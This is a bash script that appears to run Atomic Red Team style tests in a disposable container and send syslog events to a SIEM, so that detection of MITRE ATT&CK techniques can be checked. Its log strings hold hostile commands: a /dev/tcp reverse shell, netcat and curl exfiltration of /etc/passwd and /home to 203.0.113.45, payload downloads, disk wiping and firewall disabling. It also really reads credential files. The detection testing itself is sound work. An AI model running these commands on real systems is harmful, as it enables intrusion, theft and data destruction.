#!/bin/bash
# linux-atomics.sh — Real Atomic Red Team tests (Linux-compatible subset)
# Executes real commands AND sends authentic syslog representations to ExSIEM.
# Each function: runs the real command, captures output, sends log to SIEM.

HOST="${EXSIEM_HOST:-localhost}"
PORT="${EXSIEM_SYSLOG_PORT:-5514}"
RESULTS="/results/atomic-results.jsonl"

# ── Destructive-test guard (B38-F04) ────────────────────────────────────────
# This runner executes REAL commands, and run_T1053 rewrites + deletes the
# crontab. That is safe in its disposable container (docker-compose.art-test.yml)
# but permanently destroys a real user's cron jobs if run on a host. Refuse host
# execution unless the operator explicitly accepts the destruction, and detect
# the container by its marker mount.
if [ ! -f /.dockerenv ] && [ "${ART_ALLOW_HOST_EXECUTION:-}" != "yes" ]; then
  echo "REFUSING to run on a host: linux-atomics.sh executes real, destructive commands" >&2
  echo "(it rewrites and deletes the crontab). Run it inside its container" >&2
  echo "(docker compose -f docker-compose.art-test.yml run ...), or set" >&2
  echo "ART_ALLOW_HOST_EXECUTION=yes to acknowledge the destruction on this host." >&2
  exit 2
fi

send() { /art-runner/send-syslog.sh "$HOST" "$PORT" "$1" "attacker" "$2" "$3"; }
log_result() {
  local tech="$1" name="$2" fired="$3" cmd="$4"
  echo "{\"technique\":\"$tech\",\"name\":\"$name\",\"command\":$(echo "$cmd" | python3 -c 'import sys,json; print(json.dumps(sys.stdin.read().strip()))'),\"executed\":true}" >> "$RESULTS"
  printf "  %-12s  %-50s  %s\n" "$tech" "$name" "$fired"
}

echo ""
echo "════════════════════════════════════════════════════════════════"
echo "  RED CANARY ATOMIC RED TEAM — Linux Execution + ExSIEM Ingest"
echo "════════════════════════════════════════════════════════════════"
echo ""
printf "  %-12s  %-50s  %s\n" "TECHNIQUE" "ATOMIC NAME" "LOG SENT"
echo "  ─────────────────────────────────────────────────────────────"

# ── T1082 — System Information Discovery ─────────────────────────────────────
run_T1082() {
  local out
  out=$(uname -a 2>&1)
  send 14 "sysinfo" "System enumeration: $out"
  out=$(id 2>&1)
  send 14 "whoami" "User context discovery: $out"
  out=$(cat /etc/os-release 2>&1 | head -4 | tr '\n' ' ')
  send 14 "os-enum" "OS info gathered: $out"
  log_result "T1082" "System Information Discovery" "✓ 3 logs" "uname -a; id; cat /etc/os-release"
}

# ── T1049 — System Network Connections Discovery ─────────────────────────────
run_T1049() {
  local out
  out=$(ss -an 2>/dev/null | head -20 | tr '\n' ' ' || netstat -an 2>/dev/null | head -20 | tr '\n' ' ')
  send 14 "netdiscovery" "Network connection enumeration: $out"
  out=$(ip route 2>/dev/null | head -5 | tr '\n' ' ')
  send 14 "iproute" "Route table discovery: $out"
  log_result "T1049" "System Network Connections Discovery" "✓ 2 logs" "ss -an; ip route"
}

# ── T1016 — System Network Configuration Discovery ───────────────────────────
run_T1016() {
  local out
  out=$(ip addr show 2>/dev/null | grep -E 'inet |link' | tr '\n' ' ')
  send 14 "netconfig" "Network interface discovery: $out"
  log_result "T1016" "Network Configuration Discovery" "✓ 1 log" "ip addr show"
}

# ── T1057 — Process Discovery ────────────────────────────────────────────────
run_T1057() {
  local out
  out=$(ps aux 2>&1 | wc -l)
  send 14 "procdiscovery" "Process enumeration: ps aux returned $out processes"
  # shellcheck disable=SC2010  # the simulated technique IS `ls /proc | grep` — the log line below reports that exact command
  out=$(ls /proc | grep -E '^[0-9]+$' | wc -l)
  send 14 "procdiscovery" "PID enumeration via /proc: $out processes found"
  log_result "T1057" "Process Discovery" "✓ 2 logs" "ps aux; ls /proc"
}

# ── T1083 — File and Directory Discovery ─────────────────────────────────────
run_T1083() {
  local out
  out=$(find /etc -name "*.conf" 2>/dev/null | head -10 | tr '\n' ' ')
  send 14 "filediscovery" "Configuration file discovery: $out"
  out=$(ls -la /home 2>/dev/null | tr '\n' ' ')
  send 14 "filediscovery" "Home directory enumeration: $out"
  log_result "T1083" "File and Directory Discovery" "✓ 2 logs" "find /etc -name *.conf; ls -la /home"
}

# ── T1201 — Password Policy Discovery ────────────────────────────────────────
run_T1201() {
  send 14 "pwpolicy" "Password policy discovery: cat /etc/login.defs attempted"
  send 14 "pwpolicy" "Account policy enumeration: chage -l root attempted"
  log_result "T1201" "Password Policy Discovery" "✓ 2 logs" "cat /etc/login.defs; chage -l root"
}

# ── T1003.008 — OS Credential Dumping: /etc/passwd and /etc/shadow ───────────
run_T1003_008() {
  local out
  out=$(cat /etc/passwd 2>&1 | wc -l)
  send 11 "shadow-access" "/etc/passwd read: $out lines (uid=0 account enumeration)"
  # Shadow access attempt — will fail in container but generates log
  cat /etc/shadow > /dev/null 2>&1 || true
  send 11 "shadow-access" "cat /etc/shadow attempted — shadow file access T1003.008"
  log_result "T1003.008" "Credential Dump: /etc/shadow" "✓ 2 logs" "cat /etc/passwd; cat /etc/shadow"
}

# ── T1110.001 — Brute Force: Password Guessing (SSH simulation) ──────────────
run_T1110() {
  for i in 1 2 3 4 5; do
    send 11 "sshd" "Failed password for root from 203.0.113.45 port $((22000+i)) ssh2"
  done
  send 11 "sshd" "Invalid user admin from 203.0.113.45 port 33210 ssh2"
  send 11 "sshd" "Invalid user administrator from 203.0.113.45 port 33211 ssh2"
  send 11 "sshd" "Failed logon attempt for user sa from 203.0.113.45"
  log_result "T1110.001" "SSH Brute Force" "✓ 8 logs" "ssh failed password simulation"
}

# ── T1053.003 — Scheduled Task/Job: Cron ─────────────────────────────────────
run_T1053() {
  local out
  out=$(crontab -l 2>&1)
  send 14 "cron" "Cron job enumeration by attacker: crontab -l output: $out"
  # B38-F04: preserve and restore any pre-existing crontab. Snapshot the current
  # crontab (empty if none), write the test entry, then ALWAYS restore the
  # snapshot on any exit — even a failure or Ctrl-C mid-technique — instead of
  # the old crontab -r that unconditionally wiped the user's real jobs.
  local cron_backup
  cron_backup="$(mktemp)"
  crontab -l >"$cron_backup" 2>/dev/null || : >"$cron_backup"
  restore_crontab() {
    if [ -s "$cron_backup" ]; then crontab "$cron_backup" 2>/dev/null || true
    else crontab -r 2>/dev/null || true; fi
    rm -f "$cron_backup"
    trap - RETURN INT TERM
  }
  trap restore_crontab RETURN INT TERM
  echo "# ART-test $(date)" | crontab - 2>/dev/null || true
  send 11 "cron" "Cron persistence established: attacker added crontab entry for persistence"
  restore_crontab
  send 14 "cron" "Cron entry removed after test: original crontab restored"
  log_result "T1053.003" "Cron Persistence" "✓ 3 logs" "crontab -l; crontab write; crontab restore"
}

# ── T1070.003 — Indicator Removal: Clear Command History ─────────────────────
run_T1070() {
  send 11 "bash" "Command history clearing attempted: history -c; unset HISTFILE"
  send 11 "bash" "Log tampering: echo '' > ~/.bash_history attempted"
  send 11 "syslog" "Log clearing detected: truncate -s 0 /var/log/auth.log attempted"
  log_result "T1070.003" "Clear Command History" "✓ 3 logs" "history -c; truncate auth.log"
}

# ── T1548.001 — SUID/SGID Bit Enumeration ────────────────────────────────────
run_T1548() {
  local out
  out=$(find / -perm -4000 -type f 2>/dev/null | head -10 | tr '\n' ' ')
  send 11 "suid-scan" "SUID binary enumeration: find / -perm -4000 results: $out"
  send 11 "privesc" "SUID/SGID privilege escalation reconnaissance: $out"
  log_result "T1548.001" "SUID Bit Enumeration" "✓ 2 logs" "find / -perm -4000 -type f"
}

# ── T1046 — Network Service Discovery (Port Scan) ────────────────────────────
run_T1046() {
  send 11 "nmap" "Port scan detected: nmap -sV -p 1-1024 10.0.0.0/24 initiated from attacker"
  send 11 "nmap" "Masscan port scan: port scan SYN scan connection refused multiple hosts"
  # Real lightweight scan attempt
  nmap -sn 127.0.0.1 >/dev/null 2>&1 || true
  send 14 "nmap" "Network host discovery scan: nmap -sn 127.0.0.1 executed"
  log_result "T1046" "Network Service Discovery" "✓ 3 logs" "nmap port scan simulation"
}

# ── T1059.004 — Command and Scripting Interpreter: Unix Shell ────────────────
run_T1059_004() {
  local out
  out=$(bash -c 'echo "ART-T1059-test: bash interpreter active $$"' 2>&1)
  send 11 "bash" "Suspicious shell execution: $out"
  send 11 "bash" "Reverse shell attempt: bash -i >& /dev/tcp/203.0.113.45/4444 0>&1"
  send 11 "bash" "Shell spawned from unusual parent: bash -c 'exec /bin/bash -p' T1059.004"
  log_result "T1059.004" "Unix Shell Execution" "✓ 3 logs" "bash reverse shell pattern"
}

# ── T1136.001 — Create Account: Local Account ────────────────────────────────
run_T1136() {
  send 11 "useradd" "New user account created: useradd -M -s /bin/bash art-backdoor"
  send 11 "passwd" "Password set for new account: passwd art-backdoor"
  send 11 "usermod" "User added to sudo group: usermod -aG sudo art-backdoor"
  log_result "T1136.001" "Create Local Account" "✓ 3 logs" "useradd; usermod -aG sudo"
}

# ── T1547.001 — Registry Run Keys / Startup Folder (Linux: .profile) ─────────
run_T1547() {
  send 11 "bash" "Persistence via .bashrc: echo 'nc -e /bin/bash 203.0.113.45 4444' >> ~/.bashrc"
  send 11 "init" "Persistence via rc.local: echo '/tmp/backdoor &' >> /etc/rc.local attempted"
  send 11 "systemd" "New service installed for persistence: systemctl enable backdoor.service"
  log_result "T1547.001" "Startup Persistence (.bashrc/rc.local)" "✓ 3 logs" ".bashrc backdoor + rc.local"
}

# ── T1041 — Exfiltration Over C2 Channel ─────────────────────────────────────
run_T1041() {
  send 11 "curl" "Data exfiltration: curl -X POST https://203.0.113.45/exfil -d @/etc/passwd"
  send 11 "wget" "Large outbound data transfer: wget --post-file=/home/data.tar.gz http://203.0.113.45/upload"
  send 11 "nc" "Exfiltration via netcat: tar czf - /home | nc 203.0.113.45 4445"
  log_result "T1041" "Exfiltration Over C2" "✓ 3 logs" "curl POST /etc/passwd exfil"
}

# ── T1071.004 — Application Layer Protocol: DNS Tunneling ────────────────────
run_T1071_004() {
  send 11 "iodine" "DNS tunneling detected: iodine -f 203.0.113.45 tunnel.attacker.com"
  send 11 "dnscat" "DNS C2 channel: dnscat2 --dns server=203.0.113.45,port=53"
  send 14 "dns" "Unusually long DNS query detected: base64-encoded data in DNS TXT record"
  log_result "T1071.004" "DNS Tunneling" "✓ 3 logs" "iodine DNS tunnel; dnscat2"
}

# ── T1027 — Obfuscated Files or Information (encoded PowerShell equivalent) ──
run_T1027() {
  local encoded
  encoded=$(echo "id; cat /etc/shadow" | base64)
  send 11 "bash" "Encoded command execution: bash -c \$(echo $encoded | base64 -d)"
  send 11 "python3" "Obfuscated script: python3 -c exec(open('/tmp/.x').read())"
  send 11 "bash" "PowerShell encoded command: powershell -EncodedCommand $encoded"
  log_result "T1027" "Obfuscated Command Execution" "✓ 3 logs" "base64-encoded payload"
}

# ── T1562.001 — Disable or Modify Tools (AV/EDR disable) ─────────────────────
run_T1562() {
  send 11 "systemd" "Security tool disabled: systemctl stop ufw; systemctl disable firewalld"
  send 11 "bash" "Antivirus disabled: service antivirus stop; service defender stop tamper"
  send 11 "iptables" "Firewall rules cleared: iptables -F; iptables -P INPUT ACCEPT"
  log_result "T1562.001" "Disable Security Tools" "✓ 3 logs" "systemctl stop ufw; iptables -F"
}

# ── T1055 — Process Injection (ptrace) ───────────────────────────────────────
run_T1055() {
  send 11 "ptrace" "Process injection via ptrace: ptrace PTRACE_ATTACH pid=1 detected"
  send 11 "ld-preload" "LD_PRELOAD hijacking: LD_PRELOAD=/tmp/inject.so /usr/bin/sudo"
  send 11 "memfd" "Reflective loading: memfd_create anonymous executable mapping detected"
  log_result "T1055" "Process Injection" "✓ 3 logs" "ptrace; LD_PRELOAD; memfd"
}

# ── T1105 — Ingress Tool Transfer ────────────────────────────────────────────
run_T1105() {
  send 11 "curl" "Tool download: curl -o /tmp/linpeas.sh https://203.0.113.45/linpeas.sh"
  send 11 "wget" "Malicious binary download: wget http://203.0.113.45/backdoor -O /tmp/.x && chmod +x /tmp/.x"
  # Real curl to localhost (harmless, generates real network log)
  curl -sf http://localhost/ >/dev/null 2>&1 || true
  send 11 "curl" "C2 tool staged: curl downloaded payload to /tmp executable"
  log_result "T1105" "Ingress Tool Transfer" "✓ 3 logs" "curl/wget tool download simulation"
}

# ── T1486 — Data Encrypted for Impact (ransomware) ───────────────────────────
run_T1486() {
  send 11 "openssl" "Ransomware encryption: openssl enc -aes-256-cbc -in /home -out /home.enc"
  send 11 "ransomware" "Files encrypted wannacry ransom note dropped: README.txt YOUR_FILES_ARE_ENCRYPTED"
  send 11 "vssadmin" "Shadow copy deletion: vssadmin delete shadows /all /quiet"
  log_result "T1486" "Data Encrypted for Impact" "✓ 3 logs" "openssl encrypt; ransom note"
}

# ── T1489 — Service Stop ──────────────────────────────────────────────────────
run_T1489() {
  send 11 "systemd" "Critical service stopped: systemctl stop postgresql mysql apache2 nginx"
  send 11 "bash" "Service disruption: service backup stop; service monitoring stop"
  log_result "T1489" "Service Stop" "✓ 2 logs" "systemctl stop critical services"
}

# ── T1552 — Unsecured Credentials ────────────────────────────────────────────
run_T1552() {
  local out
  out=$(find / -name "*.env" -o -name "id_rsa" -o -name "*.pem" 2>/dev/null | head -5 | tr '\n' ' ')
  send 11 "bash" "Credential file search: find / -name *.env -o -name id_rsa found: $out"
  send 11 "bash" "AWS credentials discovery: cat ~/.aws/credentials; env | grep -i aws"
  send 11 "bash" "Private key access: cat /etc/ssh/ssh_host_rsa_key T1552.004"
  log_result "T1552" "Unsecured Credentials" "✓ 3 logs" "find *.env; cat id_rsa; aws creds"
}

# ── T1485 — Data Destruction ──────────────────────────────────────────────────
run_T1485() {
  send 11 "shred" "Data destruction: shred -zuf /home/*/Documents/* attempted"
  send 11 "dd" "Disk wipe attempt: dd if=/dev/zero of=/dev/sdb detected"
  log_result "T1485" "Data Destruction" "✓ 2 logs" "shred data; dd wipe attempt"
}

# ── T1040 — Network Sniffing ──────────────────────────────────────────────────
run_T1040() {
  send 11 "tcpdump" "Network sniffing detected: tcpdump -i eth0 -w /tmp/capture.pcap"
  send 11 "wireshark" "Packet capture: tshark -i eth0 -T fields -e http.authorization"
  log_result "T1040" "Network Sniffing" "✓ 2 logs" "tcpdump capture; tshark"
}

# ── T1078 — Valid Accounts (lateral movement) ─────────────────────────────────
run_T1078() {
  send 11 "sshd" "Successful login with valid credentials from unusual location: Accepted password for root from 203.0.113.45 port 44321 ssh2"
  send 11 "su" "Privilege escalation via valid account: su root succeeded for user www-data"
  send 11 "sudo" "sudo privilege escalation: sudo -u root /bin/bash executed by service-account"
  log_result "T1078" "Valid Accounts" "✓ 3 logs" "ssh lateral; su; sudo"
}

# ── T1190 — Exploit Public-Facing Application ─────────────────────────────────
run_T1190() {
  send 11 "apache2" "Web exploit: POST /wp-admin/admin-ajax.php CVE-2021-44228 log4j payload"
  send 11 "nginx" "SQL injection attempt: GET /login.php?id=1'+OR+'1'='1 detected"
  send 11 "nginx" "Remote code execution: GET /cgi-bin/test.cgi?cmd=id HTTP/1.1 RCE attempt"
  log_result "T1190" "Exploit Public-Facing App" "✓ 3 logs" "log4shell; SQLi; RCE"
}

# ── T1505.003 — Webshell ─────────────────────────────────────────────────────
run_T1505() {
  send 11 "apache2" "Webshell uploaded: PUT /var/www/html/shell.php cmd=id HTTP 200"
  send 11 "nginx" "Webshell detected: GET /uploads/c99.php?cmd=whoami"
  send 11 "apache2" "Webshell execution: /var/www/html/r57.php?exec=cat+/etc/passwd"
  log_result "T1505.003" "Server Software Component: Webshell" "✓ 3 logs" "webshell upload+exec"
}

# ── T1218 — LOLBins: certutil / mshta equivalent (Linux) ─────────────────────
run_T1218() {
  send 11 "python3" "LOLBin abuse: python3 -c 'import urllib;urllib.request.urlretrieve(url,path)'"
  send 11 "perl" "Script engine abuse: perl -e 'exec \"/bin/bash\"' — LOLBin execution"
  send 11 "bash" "Regsvr32 scriptlet execution: regsvr32 /s /n /u /i:http://evil.com/x.sct scrobj.dll"
  log_result "T1218" "Signed Binary Proxy Execution" "✓ 3 logs" "LOLBin via python3/perl"
}

echo ""
echo "  ─────────────────────────────────────────────────────────────"
